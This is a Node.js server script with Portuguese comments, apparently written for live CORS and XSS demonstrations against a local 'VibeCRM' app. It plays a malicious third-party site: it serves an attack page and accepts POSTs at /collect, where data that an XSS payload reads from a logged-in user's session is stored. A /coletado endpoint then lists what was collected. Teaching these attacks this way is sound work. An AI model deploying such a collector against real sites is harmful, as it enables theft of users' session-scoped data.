// "Site de terceiro" usado nas demos de CORS e XSS. Roda em http://localhost:6666
// Serve só para mostrar, ao vivo, o que um site externo consegue (ou não) ler da
// API do VibeCRM reaproveitando a sessão de quem está logado no mesmo navegador.
// - GET  /          -> página que tenta ler a API do VibeCRM (localhost:3001)
// - POST /collect   -> endpoint onde a página/relatório de XSS deposita o que leu
// - GET  /coletado  -> lista o que foi coletado (para mostrar no telão)
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';

const PORT = 6666;
const coletado = [];
const pagina = fs.readFileSync(path.join(import.meta.dirname, 'evil.html'));

http
  .createServer(async (req, res) => {
    res.setHeader('access-control-allow-origin', '*');
    if (req.method === 'OPTIONS') {
      res.setHeader('access-control-allow-headers', '*');
      return res.end();
    }
    if (req.method === 'POST' && req.url === '/collect') {
      let body = '';
      for await (const c of req) body += c;
      coletado.push({ em: new Date().toISOString(), origem: req.headers.origin || req.headers.referer, dados: body });
      console.log('\n📥 Dados recebidos de', req.headers.origin || '?', '\n', body.slice(0, 2000));
      return res.end('ok');
    }
    if (req.url === '/coletado') {
      res.setHeader('content-type', 'application/json; charset=utf-8');
      return res.end(JSON.stringify(coletado, null, 2));
    }
    res.setHeader('content-type', 'text/html; charset=utf-8');
    res.end(pagina);
  })
  .listen(PORT, () => console.log(`🌐 Site de terceiro em http://localhost:${PORT}  (o que coletou: /coletado)`));
